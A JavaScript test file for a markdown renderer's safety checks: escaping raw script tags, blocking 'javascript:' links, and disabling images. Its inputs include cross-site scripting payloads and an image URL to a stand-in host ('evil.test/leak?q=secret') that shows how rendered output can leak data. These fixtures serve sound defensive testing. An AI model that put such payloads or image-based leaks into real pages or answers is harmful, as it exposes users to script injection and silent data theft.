// Safety: raw HTML must be escaped, never live.
import test from 'node:test';
import assert from 'node:assert/strict';
import { parseFragment } from 'parse5';
import { render } from '../src/index.js';
import { elements, attr } from './lib.js';

test('a raw <script> tag is escaped', () => {
  const html = render('<script>alert(1)</script>');
  assert.ok(!/<script/i.test(html), html);
  assert.equal(elements(parseFragment(html)).filter((e) => e.tagName === 'script').length, 0);
});

test('a raw <a href="javascript:..."> tag is escaped', () => {
  const html = render('<a href="javascript:alert(1)">x</a>');
  const els = elements(parseFragment(html));
  assert.equal(els.filter((e) => e.tagName === 'a').length, 0, html);
  assert.ok(!els.some((e) => /^\s*javascript:/i.test(attr(e, 'href') ?? '')), html);
});

test('markdown link syntax with a javascript: URL gets no live href', () => {
  const html = render('[x](javascript:alert(1))');
  const els = elements(parseFragment(html));
  assert.ok(!els.some((e) => /^\s*javascript:/i.test(attr(e, 'href') ?? '')), html);
});

// Opt-in: render(md, { images: false }) turns image syntax into plain text, so a rendered answer
// cannot leak data through an image URL.
test('images can be disabled', () => {
  // With images off the syntax becomes an ordinary link. A link is only fetched if a person
  // clicks it, so nothing loads automatically; the check is that no <img> is emitted.
  assert.equal(render('![alt text](https://evil.test/leak?q=secret)', { images: false }),
    '<p dir="auto">alt text</p>\n');
  assert.equal(render('[![badge](https://evil.test/b.png)](https://x.com)', { images: false }),
    '<p dir="auto"><a href="https://x.com">badge</a></p>\n');
  assert.equal(render('![](data:image/png;base64,AAAA)', { images: false }), '<p dir="auto"></p>\n');
  assert.ok(render('![x](https://evil.example/a.png)').includes('<img'), 'default still renders images');
  assert.throws(() => render('x', { images: 'false' }), TypeError);
  assert.throws(() => render('x', 'false'), TypeError);
});
